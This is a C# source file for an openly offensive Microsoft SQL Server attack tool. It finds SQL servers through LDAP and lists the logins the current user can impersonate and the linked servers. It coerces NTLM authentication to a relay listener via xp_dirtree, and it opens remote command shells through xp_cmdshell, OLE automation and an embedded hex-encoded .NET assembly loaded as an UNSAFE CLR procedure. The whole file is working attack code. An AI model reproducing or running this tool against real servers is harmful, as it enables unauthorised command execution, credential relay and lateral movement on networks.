using System;
using System.Linq;
using System.Collections.Generic;
using System.Data.SqlClient;
using System.DirectoryServices;
using System.Runtime.InteropServices;
using Microsoft.SqlServer.Server;

/*
Requires the System.Data.dll from C:\Windows\Microsoft.NET\Framework64\v4.0.30319\

Compilation:
    mcs -platform:x64 SQLAuthTest.cs -r:System.Data.dll -r:System.DirectoryServices.dll -sdk:4.8

    TODO:
        - Properly parameterise SQL queries to prevent injection... like that is an issue ;)
        - Add server link crawling, create list of end destinations and hops required to reach,
            use for nested server link execution. (complex)
        - Add nested server link functionality, perform shell functions over multiple links.
*/

namespace SQLAuthTest
{
    internal class CheckAuth
    {
        const string bannerb64 = @"
        ICAgX19fX18gX19fXyAgICBfXyAgICBfX18gICAgICAgICBfXyAgX18gIF9fX19fXyAgICAgICAgICBfXyAKICAvIF9fXy8vIF9fIFwgIC8gLyA
        gIC8gICB8IF9fICBfXy8gL18vIC9fL18gIF9fL19fICBfX19fXy8gL18KICBcX18gXC8gLyAvIC8gLyAvICAgLyAvfCB8LyAvIC8gLyBfXy8gX1
        8gXC8gLyAvIF8gXC8gX19fLyBfXy8KIF9fXy8gLyAvXy8gLyAvIC9fX18vIF9fXyAvIC9fLyAvIC9fLyAvIC8gLyAvIC8gIF9fKF9fICApIC9fI
        CAKL19fX18vXF9fX1xfXC9fX19fXy9fLyAgfF9cX18sXy9cX18vXy8gL18vXy8gIFxfX18vX19fXy9cX18vICAKICAgICAgICAgICAgICAgICAg
        ICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAgICAK";

        const string sqlExec =
            "0x4d5a90000300000004000000ffff0000b800000000000000400000000000000000000000000000000000000000000000000000" +
            "000000000000000000800000000e1fba0e00b409cd21b8014ccd21546869732070726f6772616d2063616e6e6f74206265207275" +
            "6e20696e20444f53206d6f64652e0d0d0a24000000000000005045000064860300000000000000000000000000f00022200b0208" +
            "00000800000006000000000000ee2700000020000000004000000000000020000000020000040000000000000004000000000000" +
            "00008000000002000000000000030040850000400000000000004000000000000000001000000000000020000000000000000000" +
            "00100000000000000000000000902700005b00000000400000e002000000000000000000000000000000000000006000000c0000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002000" +
            "00100000000000000000000000102000004800000000000000000000002e74657874000000fa0700000020000000080000000200" +
            "00000000000000000000000000200000602e72737263000000e00200000040000000040000000a00000000000000000000000000" +
            "00400000402e72656c6f6300000c0000000060000000020000000e000000000000000000000000000040000042d0270000000000" +
            "00000000000000000048000000020005007021000020060000010000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000001e02281c00000a2a1b300600f000000001000011730200" +
            "000a0a0672010000706f0300000a0672390000700f00fe16030000016f0400000a280500000a6f0600000a06176f0700000a0617" +
            "6f0800000a06176f0900000a06166f0a00000a06280b00000a0b07066f0c00000a076f0d00000a26730e00000a0c08076f0f0000" +
            "0a6f1000000a6f1100000a2608076f1200000a6f1000000a6f1100000a26178d0b000001251672410000701f0c20a00f00006a73" +
            "1300000aa2731400000a0d281500000a096f1600000a0916086f0400000a6f1700000a281500000a096f1800000a281500000a6f" +
            "1900000a076f1a00000add0d000000073906000000076f1b00000adc2a011000000200510091e2000d000000000000000042534a" +
            "4201000100000000000c00000076342e302e33303331390000000005006c000000f8010000237e000064020000c8020000235374" +
            "72696e6773000000002c05000050000000235553007c0500001000000023475549440000008c0500009400000023426c6f620000" +
            "000000000002000010471502000900000000fa01330016000001000000100000000200000002000000010000001d000000020000" +
            "000100000001000000030000000000ba020100000000000600120028000a0051006200060082008c000e00a100a8000e00b800a8" +
            "000a00300162000e004c015a010e00790186010e00900186010600be0128000600cc0128000600d801e2010600ee012800060002" +
            "0228000e004f02a8000e00730291020000000001000000000001000100010010000a000000110001000100582000000000861843" +
            "0001000100602000000000960063025a000100000001004900090043000100110043000100110075000a002100af000f002900bf" +
            "0013001100c6000a001100d40019001100ee00190011000901190011001c011900310038011e0031003e012500310038012b0039" +
            "0043000100310066012f0049009b010f003900a50134003100ac012f00590043003a005100430042006900f901490071000a024e" +
            "0051001b025400710025024e0071003402010031004302010079005b0201002100430001008100430001002e00eb006b0040000b" +
            "00050060000480000000000000000000000000000000006b0200000400000000000000000000008a00e201000000000400000000" +
            "000000000000008a00a800000000000400000000000000000000008a00b102000000000000003c4d6f64756c653e0053716c4578" +
            "65630053716c50726f636564757265417474726962757465004d6963726f736f66742e53716c5365727665722e53657276657200" +
            "2e63746f7200636f6d6d616e640050726f636573735374617274496e666f0053797374656d2e446961676e6f7374696373007365" +
            "745f46696c654e616d650053716c537472696e670053797374656d2e446174612e53716c5479706573004f626a65637400537973" +
            "74656d00546f537472696e6700537472696e6700436f6e636174007365745f417267756d656e7473007365745f52656469726563" +
            "745374616e646172644572726f72007365745f52656469726563745374616e646172644f7574707574007365745f437265617465" +
            "4e6f57696e646f77007365745f5573655368656c6c457865637574650050726f63657373005374617274007365745f5374617274" +
            "496e666f00537472696e674275696c6465720053797374656d2e54657874006765745f5374616e646172644f7574707574005374" +
            "7265616d5265616465720053797374656d2e494f00546578745265616465720052656164546f456e6400417070656e6400676574" +
            "5f5374616e646172644572726f720053716c446174615265636f72640053716c4d657461446174610053716c4462547970650053" +
            "797374656d2e446174610053716c436f6e74657874006765745f506970650053716c506970650053656e64526573756c74735374" +
            "61727400536574537472696e670053656e64526573756c7473526f770053656e64526573756c7473456e640057616974466f7245" +
            "7869740049446973706f7361626c6500446973706f736500436d64457865630053514c457865630052756e74696d65436f6d7061" +
            "746962696c6974794174747269627574650053797374656d2e52756e74696d652e436f6d70696c65725365727669636573006d73" +
            "636f726c69620053514c457865632e646c6c000000003743003a005c00570069006e0064006f00770073005c0053007900730074" +
            "0065006d00330032005c0063006d0064002e0065007800650000072f0063002000000d7300740064004f007500740000000894b4" +
            "a0aace6f4aab489165760fc73c00032000010401000000042001010e0320000e0500020e0e0e0420010102060001121912090520" +
            "01011209032000020420001221052001121d0e072003010e11310a062001011d122d040000123905200101122905200201080e05" +
            "000101110d0a070412091219121d12291e01000100540216577261704e6f6e457863657074696f6e5468726f77730108b77a5c56" +
            "1934e08900b82700000000000000000000de270000002000000000000000000000000000000000000000000000d0270000000000" +
            "000000000000000000000000000000000000005f436f72446c6c4d61696e006d73636f7265652e646c6c000000000048a1002040" +
            "0000000000ffe0000000000000000000000000000000000000000001001000000018000080000000000000000000000000000001" +
            "00010000003000008000000000000000000000000000000100000000004800000058400000880200000000000000000000880234" +
            "000000560053005f00560045005200530049004f004e005f0049004e0046004f0000000000bd04effe0000010000000000000000" +
            "0000000000000000003f000000000000000400000002000000000000000000000000000000440000000100560061007200460069" +
            "006c00650049006e0066006f00000000002400040000005400720061006e0073006c006100740069006f006e00000000007f00b0" +
            "04e8010000010053007400720069006e006700460069006c00650049006e0066006f000000c40100000100300030003700660030" +
            "0034006200300000001c000200010043006f006d006d0065006e007400730000002000000024000200010043006f006d00700061" +
            "006e0079004e0061006d00650000000000200000002c0002000100460069006c0065004400650073006300720069007000740069" +
            "006f006e000000000020000000300008000100460069006c006500560065007200730069006f006e000000000030002e0030002e" +
            "0030002e003000000030000800010049006e007400650072006e0061006c004e0061006d0065000000530051004c004500780065" +
            "00630000002800020001004c006500670061006c0043006f0070007900720069006700680074000000200000002c00020001004c" +
            "006500670061006c00540072006100640065006d00610072006b007300000000002000000040000c0001004f0072006900670069" +
            "006e0061006c00460069006c0065006e0061006d0065000000530051004c0045007800650063002e0064006c006c000000240002" +
            "000100500072006f0064007500630074004e0061006d0065000000000020000000280002000100500072006f0064007500630074" +
            "00560065007200730069006f006e0000002000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002000" +
            "000c000000f0a7000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000" +
            "0000000000000000000000000000000000000000000000000000000000000000000000000000000000";

         const string sqlExecHash =
            "0xb0b17b623dc0fd729d933968233acdede08c18e729e78c8a38aeac11681887fde11c41539bb0c52f1c1e3119774bfc293cc68a" +
            "1fef07510010a08a2bafddcfd9";
        // exec sp_add_trusted_assembly 0x<sha512sum>, N'<asmName>';
        // exec sp_drop_trusted_assembly 0x<sha512sum>

        const string openQuery = "SELECT * FROM OPENQUERY(\"{0}\", '{1}')";
        const string execAt = "EXEC ('{1}') AT [{0}]";

        static void Main(string[] args)
        {
            string banner = System.Text.Encoding.UTF8.GetString(Convert.FromBase64String(bannerb64));
            Console.Write(banner);

            List<string> targets = new List<string>();

            bool enumLdap = args.Contains("--query-ldap") || args.Contains("-q");
            bool doPathInjection = args.Contains("--do-unc") || args.Contains("-n");
            bool doSqlShell = args.Contains("--sql-shell") || args.Contains("-s");
            bool doXpCmdShell = args.Contains("--xp-cmdshell") || args.Contains("-x");
            bool doOleShell = args.Contains("--ole-shell") || args.Contains("-o");
            bool doClrShell = args.Contains("--clr-shell") || args.Contains("-c");

            string target = GetArgument(args, "--target") ?? GetArgument(args, "-t") ?? String.Empty;
            string lhost = GetArgument(args, "--lhost") ?? GetArgument(args, "-l") ?? String.Empty;
            string executeAs = GetArgument(args, "--execute-as") ?? GetArgument(args, "-a") ?? String.Empty;
            string srvLink = GetArgument(args, "--srv-link") ?? GetArgument(args, "-r") ?? String.Empty;
            string database = GetArgument(args, "--database") ?? GetArgument(args, "-b") ?? "master";
            string username = GetArgument(args, "--username") ?? GetArgument(args, "-u") ?? String.Empty;
            string password = GetArgument(args, "--password") ?? GetArgument(args, "-p") ?? String.Empty;

            if (target == String.Empty)
            {
                Console.WriteLine("\nUsage:\n\tSQLAuthtest.exe --target <target>");
                Console.WriteLine("Options:");
                Console.WriteLine("\t--target, -t\n\t\t(Required) Specify the target, can be domian or single host");
                Console.WriteLine("\t--username, -u\n\t\t(Optional) Use for connection with SQL server native authentication.");
                Console.WriteLine("\t--password, -p\n\t\t(Optional) Use for connection with SQL server native authentication. If omitted will use stdin.");
                Console.WriteLine("\t--srv-link, -r\n\t\t(Optional) Run a shell option on a linked server");
                Console.WriteLine("\t--database, -d\n\t\t(Optional) Select a database to connect to, defaults to master.");
                Console.WriteLine("\t--lhost, -l\n\t\t(Required for --do-unc) The IP address of responder or ntlmrelayx listener.");
                Console.WriteLine("\t--execute-as, -a\n\t\t(Optional) Impersonate another login.");
                Console.WriteLine("Flags:");
                Console.WriteLine("\t--query-ldap, -q\n\t\t(Optional) Specify domain as --target. Does an LDAP lookup for SQL Servers and enumerates for exploits.");
                Console.WriteLine("\t--do-unc, -n\n\t\t(Optional) Perform xp_dirtree to coerce authentication.");
                Console.WriteLine("\t--sql-shell, -s\n\t\t(Optional) Drop into an SQL like shell, type 'exit' to end. Cannot be used with other options.");
                Console.WriteLine("\t--xp-cmdshell, -x\n\t\t(Optional) Drop into a pseudo shell using xp_cmdshell.");
                Console.WriteLine("\t--ole-shell, -o\n\t\t(Optional) Drop into a pseudo shell using OLE Automation.");
                Console.WriteLine("\t--clr-shell, -c\n\t\t(Optional) Drop into a pseudo shell using embedded .NET stored procedure.");
                Environment.Exit(1);
            }

            if (doPathInjection && lhost == String.Empty)
            {
                Console.WriteLine("[x] --lhost is required when using --do-unc");
                Environment.Exit(1);
            }
            if (doSqlShell && (doPathInjection || enumLdap || doXpCmdShell))
            {
                Console.WriteLine("[x] --sql-shell cannot be used with any other shell");
                Environment.Exit(1);
            }
            if (doXpCmdShell && (doPathInjection || enumLdap || doSqlShell))
            {
                Console.WriteLine("[x] --xp-cmdshell cannot be used with any other shell options");
                Environment.Exit(1);
            }
            if (username != String.Empty && password == String.Empty)
            {
                password = GetPassword();
            }
            if (srvLink != String.Empty && !(doSqlShell || doXpCmdShell || doOleShell || doClrShell))
            {
                Console.WriteLine("[x] --srv-link must be used with one of the shell options, --sql-shell, --xp-cmdshell, --ole-shell, or --clr-shell");
                Environment.Exit(1);
            }

            // Enumerate the domain for SPN's indicative of an SQL server.
            if (enumLdap)
            {
                Console.WriteLine("[+] Querying domain {0}", target);

                Dictionary<string, string[]>[] ldapSearch = null;

                try
                {
                    ldapSearch = DoLdapLookup(target,
                        "(&(!objectClass=computer)(servicePrincipalName=MSSQLSvc*))",
                        new string[] { "servicePrincipalName" });
                }
                catch (COMException ex)
                {
                    Console.WriteLine("[x] Error: {0}", ex.Message.Trim());
                    Environment.Exit(3);
                }

                if (ldapSearch == null)
                {
                    Console.WriteLine("[x] No SQL servers found in the domain");
                    Environment.Exit(3);
                }

                foreach (Dictionary<string, string[]> ldapResult in ldapSearch)
                {
                    if (ldapResult.ContainsKey("servicePrincipalName"))
                    {
                        foreach (string spn in ldapResult["servicePrincipalName"])
                        {
                            string host = spn.Split('/')[1].Split(':')[0];
                            if (!targets.Contains(host))
                            {
                                targets.Add(host);
                            }
                        }
                    }
                }
            }
            else
            {
                targets.Add(target);
            }

            foreach (string server in targets)
            {
                Console.WriteLine(CentreText(server, '-', 80));
                Console.WriteLine();
                string conString;
                if (username != String.Empty && password != String.Empty)
                {
                    conString = String.Format(
                        "Server={0};Database={1};User Id={2};Password={3};Integrated Security=False;Connection Timeout=10",
                        server, database, username, password);
                }
                else
                {
                    conString = String.Format(
                        "Server={0};Database={1};Integrated Security=True;Connection Timeout=10",
                        server, database);
                }

                SqlConnection conn = new SqlConnection(conString);

                try
                {
                    conn.Open();
                    Console.WriteLine("[+] Authentication to {0} successful!", server);
                }
                catch (SqlException ex)
                {
                    Console.WriteLine("[x] Authentication not successful: {0}", ex.Message);
                    continue;
                }

                try
                {
                    string currentUser = (string)DoSqlQuery(ref conn, "SELECT SYSTEM_USER;")[1][0];
                    Console.WriteLine("[+] Logged in as {0}", currentUser);
                    string mappedUser = (string)DoSqlQuery(ref conn, "SELECT USER_NAME();")[1][0];
                    Console.WriteLine("[+] Mapped to user {0}", mappedUser);
                    object[] serverRoles = DoSqlQuery(ref conn,
                        "SELECT IS_SRVROLEMEMBER('public') 'Public', IS_SRVROLEMEMBER('sysadmin') 'SysAdmin'")[1];
                    Console.WriteLine("[+] Current server roles, Public = {0}, Sysadmin = {1}",
                        (int)serverRoles[0] == 1, (int)serverRoles[1] == 1);


                    object[][] impersonationQuery = DoSqlQuery(ref conn,
                        "SELECT DISTINCT b.NAME FROM sys.server_permissions a " +
                        "INNER JOIN sys.server_principals b ON a.grantor_principal_id = b.principal_id " +
                        "WHERE a.permission_name = 'IMPERSONATE';");

                    if (impersonationQuery.Length > 1)
                    {
                        Console.WriteLine("[+] The user {0} can impersonate the folowing users.", mappedUser);
                        for (int i = 1; i < impersonationQuery.Length; i++)
                        {
                            string impMappedUser = (string)DoSqlQuery(ref conn, String.Format(
                                "EXECUTE AS LOGIN = '{0}'; SELECT USER_NAME(); REVERT;", impersonationQuery[i][0]))[1][0];
                            Console.WriteLine("\t- Login: {0} Mapped to user: {1}", impersonationQuery[i][0], impMappedUser);
                        }
                    }


                    try
                    {
                        if (executeAs != String.Empty)
                        {
                            Console.WriteLine("[+] Imersonating login {0}", executeAs);
                            DoSqlQuery(ref conn, String.Format("EXECUTE AS LOGIN = '{0}';", executeAs));
                        }
                    }
                    catch (SqlException ex)
                    {
                        Console.WriteLine("[x] ERROR: {0}", ex.Message.ToString());
                    }

                    object[][] serverLinks = DoSqlQuery(ref conn,
                        "SELECT s.name, p.name from sys.servers s\n" +
                        "JOIN sys.linked_logins l on s.server_id = l.server_id\n" +
                        "LEFT JOIN sys.server_principals p on l.local_principal_id = p.principal_id\n" +
                        "WHERE s.name != @@servername;"
                    );

                    if (serverLinks.Length > 1)
                    {
                        Console.WriteLine("[+] The following server links are available.");
                        for (int i = 1; i < serverLinks.Length; i++)
                        {
                            try
                            {
                                string linkLogin = DoSqlQuery(ref conn,
                                    String.Format(openQuery, serverLinks[i][0], "SELECT SYSTEM_USER;"))[1][0].ToString();

                                Console.WriteLine("\t- Server: {0}, Remote User: {1}", serverLinks[i][0], linkLogin);
                            }
                            catch (SqlException ex)
                            {
                                if (ex.Message.Contains("no login-mapping exists"))
                                {
                                    Console.WriteLine("\t- Server: {0}, Mapped to local login: {1} (Use --execute-as {1})",
                                        serverLinks[i][0], serverLinks[i][1]);
                                }
                                else
                                {
                                    Console.WriteLine("\t- Server: {0}, Error: {1}", serverLinks[i][0], ex.Message);
                                    // Console.WriteLine(String.Format("\t{0}", ex.Message));
                                }
                            }
                        }
                    }

                    if (doPathInjection)
                    {
                        DoSqlQuery(ref conn, String.Format(
                            "EXEC master..xp_dirtree \"\\\\{0}\\hack\"", lhost));
                        Console.WriteLine("[+] Executing xp_dirtree UNC path injection, listen for a connection at {0}", lhost);
                    }

                    try
                    {
                        // add permission check here
                        if (doSqlShell) DoSqlShell(ref conn, srvLink);
                        if (doXpCmdShell) DoXpCmdShell(ref conn, srvLink);
                        if (doOleShell) DoOleShell(ref conn, srvLink);
                        if (doClrShell) DoClrShell(ref conn, srvLink);
                    }
                    catch (SqlException ex)
                    {
                        Console.WriteLine("[x] ERROR: {0}", ex.Message.ToString());
                    }
                }
                finally
                {
                    conn.Close();
                    Console.WriteLine("[+] Closed connection.\n");
                }
            }
            Console.WriteLine(String.Empty.PadLeft(80, '-'));
        }

        static object[][] DoSqlQuery(ref SqlConnection conn, string query)
        {
            List<object[]> result = new List<object[]>();
            SqlCommand command = new SqlCommand(query, conn);
            using (SqlDataReader reader = command.ExecuteReader())
            {
                while (reader.Read())
                {
                    if (result.Count == 0)
                    {
                        object[] colNames = new object[reader.FieldCount];
                        for (int i = 0; i < reader.FieldCount; i++)
                        {
                            colNames[i] = reader.GetName(i);
                        }
                        result.Add(colNames);
                    }

                    object[] row = new object[reader.FieldCount];
                    reader.GetValues(row);
                    result.Add(row);
                }
            }
            return result.ToArray();
        }

        static Dictionary<string, string[]>[] DoLdapLookup(string domain, string filter, string[] properties)
        {
            List<Dictionary<string, string[]>> result = new List<Dictionary<string, string[]>>();

            using (DirectoryEntry directoryEntry = new DirectoryEntry("LDAP://" + domain))
            {
                using (DirectorySearcher searcher = new DirectorySearcher(directoryEntry))
                {
                    searcher.Filter = filter;
                    searcher.PageSize = 1000;

                    foreach (string property in properties)
                    {
                        searcher.PropertiesToLoad.Add(property);
                    }

                    using (SearchResultCollection searchResults = searcher.FindAll())
                    {
                        foreach (SearchResult searchResult in searchResults)
                        {
                            Dictionary<string, string[]> ldapAttrib = new Dictionary<string, string[]>();
                            foreach (string property in properties)
                            {
                                if (searchResult.Properties.Contains(property))
                                {
                                    List<string> values = new List<string>();

                                    foreach (string value in searchResult.Properties[property])
                                    {
                                        values.Add(value);
                                    }
                                    ldapAttrib.Add(property, values.ToArray());
                                }
                            }
                            result.Add(ldapAttrib);
                        }
                    }

                }
            }
            return result.ToArray();
        }

        static void DoSqlShell(ref SqlConnection conn, string srvLink)
        {
            if (srvLink != String.Empty)
                Console.WriteLine("[+] Running SQL shell on remote server {0}.", srvLink);
            Console.WriteLine("Enter SQL query followed by GO; on a line by itself type 'exit' to end.");

            while (true)
            {
                List<string> sqlQueryLines = new List<string>();
                string sqlQuery = String.Empty;
                int lineNo = 0;

                while (true)
                {
                    Console.Write("SQL {0}> ", lineNo);
                    string sqlLine = Console.ReadLine();
                    if (sqlLine.ToLower() == "go;" || sqlLine.ToLower() == "go") break;
                    if (sqlLine.ToLower() == "exit") return;
                    if (sqlLine != String.Empty)
                    {
                        sqlQueryLines.Add(sqlLine);
                        lineNo++;
                    }
                }

                if (srvLink != String.Empty && sqlQueryLines.Count > 0)
                {
                    sqlQuery = ExecAt(String.Join("\r\n", sqlQueryLines), srvLink);
                }
                else
                {
                    sqlQuery = String.Join("\r\n", sqlQueryLines);
                }

                if (sqlQuery != String.Empty)
                {
                    if (sqlQuery.ToLower() == "exit")
                    {
                        break;
                    }
                    else
                    {
                        object[][] sqlResult = null;
                        try
                        {
                            sqlResult = DoSqlQuery(ref conn, sqlQuery);
                        }
                        catch (SqlException ex)
                        {
                            Console.WriteLine("[x] Error: {0}", ex.Message.Trim());
                            continue;
                        }

                        // Row based output
                        /*
                        for (int i = 1; i < sqlResult.Length; i++)
                        {
                            Console.WriteLine(CentreText(String.Format("Result {0}", i), '-', 80));
                            for (int j = 0; j < sqlResult[i].Length; j++)
                            {
                                Console.WriteLine("{0}: {1} ", sqlResult[0][j], sqlResult[i][j]);
                            }
                            Console.WriteLine();
                        }
                        */

                        for (int i = 0; i < sqlResult.Length; i++)
                        {
                            if (i == 0) Console.WriteLine(string.Empty.PadLeft(80, '-'));
                            foreach (object col in sqlResult[i])
                            {
                                Console.Write("| {0} ", col);
                            }
                            Console.WriteLine("|");

                            if (i == 0) Console.WriteLine(string.Empty.PadLeft(80, '-'));
                        }
                    }
                }
            }
        }

        static void DoXpCmdShell(ref SqlConnection conn, string srvLink)
        {
            try
            {
                if (srvLink != String.Empty)
                    Console.WriteLine("[+] Running pseudo xp_cmdshell on remote server {0}.", srvLink);

                Console.WriteLine("[+] Enabling xp_cmdshell type 'exit' to end.");

                string enableXPCmdShell = "EXEC sp_configure 'Show Advanced Options', 1; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;\r\n";
                if (srvLink != String.Empty) enableXPCmdShell = ExecAt(enableXPCmdShell, srvLink);
                DoSqlQuery(ref conn, enableXPCmdShell);

                while (true)
                {
                    Console.Write("xp_cmdshell> ");
                    string shellCmd = Console.ReadLine();
                    if (shellCmd.ToLower() == "exit") return;
                    Console.WriteLine();
                    string xPCmdShellCmd = String.Format("EXEC xp_cmdshell '{0}';", shellCmd);
                    if (srvLink != String.Empty) xPCmdShellCmd = ExecAt(xPCmdShellCmd, srvLink);
                    object[][] stdOut = DoSqlQuery(ref conn, xPCmdShellCmd);
                    for (int i = 1; i < stdOut.Length; i++)
                    {
                        Console.WriteLine(stdOut[i][0]);
                    }
                }
            }
            finally
            {
                Console.WriteLine("[+] Disabling xp_cmdshell.");
                string disableXPCmdShell = "EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Show Advanced Options', 0; RECONFIGURE;\r\n";
                if (srvLink != String.Empty) disableXPCmdShell = ExecAt(disableXPCmdShell, srvLink);
                DoSqlQuery(ref conn, disableXPCmdShell);
            }
        }

        static void DoOleShell(ref SqlConnection conn, string srvLink)
        {
            try
            {
                if (srvLink != String.Empty)
                    Console.WriteLine("[+] Running pseudo OLE shell on remote server {0}.", srvLink);
                Console.WriteLine("[+] Enabling OLE Automation Procedures, type 'exit' to end.");
                string enableOLE = "EXEC sp_configure 'Show Advanced Options', 1; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Ole Automation Procedures', 1; RECONFIGURE;\r\n";

                if (srvLink != String.Empty) enableOLE = ExecAt(enableOLE, srvLink);

                DoSqlQuery(ref conn, enableOLE);
                while (true)
                {
                    Console.Write("ole_shell> ");
                    string shellCmd = Console.ReadLine();
                    if (shellCmd.ToLower() == "exit") return;
                    Console.WriteLine();

                    string oLEShellCmd = String.Format(
                            "DECLARE @shell INT, @oExec INT, @rc INT, @status INT;\r\n" +
                            "CREATE TABLE #stdOut (OutputContent NVARCHAR(MAX));\r\n" +
                            "EXEC sp_OACreate 'WScript.Shell', @shell OUTPUT;" +
                            "EXEC sp_OAMethod @shell, 'Exec', @oExec OUTPUT, 'cmd /c \"{0}\"';\r\n" +
                            "SET @status = 0;\r\n" +
                            "WHILE @status = 0\r\n" +
                            "BEGIN \r\n" +
                            "    EXEC sp_OAGetProperty @oExec, 'Status', @status OUTPUT;\r\n" +
                            "    WAITFOR DELAY '00:00:01';\r\n" +
                            "END\r\n" +
                            "INSERT INTO #stdOut (OutputContent)\r\n" +
                            "EXEC sp_OAGetProperty @oExec, 'StdOut.ReadAll';\r\n" +
                            "SELECT OutputContent FROM #stdOut;\r\n" +
                            "DROP TABLE #stdOut;\r\n" +
                            "EXEC sp_OADestroy @oExec;\r\n" +
                            "EXEC sp_OADestroy @shell;\r\n"
                        , shellCmd);

                    if (srvLink != String.Empty) oLEShellCmd = ExecAt(oLEShellCmd, srvLink);
                    object[][] stdOut = DoSqlQuery(ref conn, oLEShellCmd);
                    for (int i = 1; i < stdOut.Length; i++)
                    {
                        Console.WriteLine(stdOut[i][0]);
                    }
                }
            }
            finally
            {
                Console.WriteLine("[+] Disabling oleshell.");
                string disableOLE = "EXEC sp_configure 'Ole Automation Procedures', 0; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Show Advanced Options', 0; RECONFIGURE;\r\n";
                if (srvLink != String.Empty) disableOLE = ExecAt(disableOLE, srvLink);
                DoSqlQuery(ref conn, disableOLE);
            }
        }

        static void DoClrShell(ref SqlConnection conn, string srvLink)
        {
            try
            {
                if (srvLink != String.Empty)
                    Console.WriteLine("[+] Running pseudo CLR shell on remote server {0}.", srvLink);
                Console.WriteLine("[+] Enabling CLRshell type 'exit' to end.");

                string enableCLR = "USE msdb;\r\n" +
                    "EXEC sp_configure 'Show Advanced Options', 1; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Clr Enabled', 1; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Clr Strict Security', 0; RECONFIGURE;\r\n";
                if (srvLink != String.Empty) enableCLR = ExecAt(enableCLR, srvLink);

                DoSqlQuery(ref conn, enableCLR);
                try
                {
                    string addTrust = String.Format("EXEC sp_add_trusted_assembly {0}, N'ClrShell';\r\n", sqlExecHash);
                    if (srvLink != String.Empty) addTrust = ExecAt(addTrust, srvLink);
                    DoSqlQuery(ref conn, addTrust);
                }
                catch (SqlException ex)
                {
                    Console.WriteLine("[x] Error: {0}", ex.Message);
                }
                try
                {
                    string createAssembly = String.Format("CREATE ASSEMBLY ClrShell FROM {0} WITH PERMISSION_SET = UNSAFE;\r\n", sqlExec);
                    if (srvLink != String.Empty) createAssembly = ExecAt(createAssembly, srvLink);
                    DoSqlQuery(ref conn, createAssembly);
                }
                catch (SqlException ex)
                {
                    Console.WriteLine("[x] Error: {0}", ex.Message);
                }
                try
                {
                    string createProcedure = "CREATE PROCEDURE dbo.cmdExec @command NVARCHAR (4000) AS EXTERNAL NAME ClrShell.SqlExec.CmdExec;\r\n";
                    if (srvLink != String.Empty) createProcedure = ExecAt(createProcedure, srvLink);
                    DoSqlQuery(ref conn, createProcedure);
                }
                catch (SqlException ex)
                {
                    Console.WriteLine("[x] Error: {0}", ex.Message);
                }
                while (true)
                {
                    Console.Write("clrshell> ");
                    string shellCmd = Console.ReadLine();
                    if (shellCmd.ToLower() == "exit") return;
                    Console.WriteLine();
                    string storedProcCmd = String.Format("EXEC cmdExec '{0}';", shellCmd);
                    if (srvLink != String.Empty) storedProcCmd = ExecAt(storedProcCmd, srvLink);
                    object[][] stdOut = DoSqlQuery(ref conn, storedProcCmd);
                    for (int i = 1; i < stdOut.Length; i++)
                    {
                        Console.WriteLine(stdOut[i][0]);
                    }
                }
            }
            finally
            {
                Console.WriteLine("[+] Cleaning up CLRshell.");
                string dropProcedure = "DROP PROCEDURE cmdExec;\r\n" +
                    "DROP ASSEMBLY ClrShell;\r\n" +
                    String.Format("EXEC sp_drop_trusted_assembly {0};\r\n", sqlExecHash);
                if (srvLink != String.Empty) dropProcedure = ExecAt(dropProcedure, srvLink);
                DoSqlQuery(ref conn, dropProcedure);
                string disableCLR = "EXEC sp_configure 'Clr Enabled', 0; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Clr Strict Security', 1; RECONFIGURE;\r\n" +
                    "EXEC sp_configure 'Show Advanced Options', 0; RECONFIGURE;\r\n";
                if (srvLink != String.Empty) disableCLR = ExecAt(disableCLR, srvLink);
                DoSqlQuery(ref conn, disableCLR);
            }
        }
        static string CentreText(string input, char padChar, int width)
        {
            int padSize = (width - input.Length - 2) / 2;
            return String.Format(" {0} ", input)
                .PadLeft(padSize + input.Length, padChar)
                .PadRight(width, padChar);
        }

        static string GetArgument(IEnumerable<string> args, string option)
        {
            return args.SkipWhile(i => i != option).Skip(1).DefaultIfEmpty(null).First();
        }

        static string GetPassword()
        {
            string password = string.Empty;
            ConsoleKeyInfo key;

            Console.Write("Password: ");

            do
            {
                key = Console.ReadKey(true);
                if (key.Key != ConsoleKey.Backspace && key.Key != ConsoleKey.Enter)
                {
                    password += key.KeyChar;
                    Console.Write('*');
                }
                else if (key.Key == ConsoleKey.Backspace && password.Length > 0)
                {
                    Console.Write("\b \b");
                    password = password.Remove(password.Length - 1);
                }
            }
            while (key.Key != ConsoleKey.Enter);
            Console.WriteLine();

            return password;
        }

        static string OpenQuery(string query, string srvLink)
        {
            return String.Format(openQuery, srvLink, query.Replace("'", "''"));
        }

        static string ExecAt(string query, string srvLink)
        {
            return String.Format(execAt, srvLink, query.Replace("'", "''"));
        }
    }
}

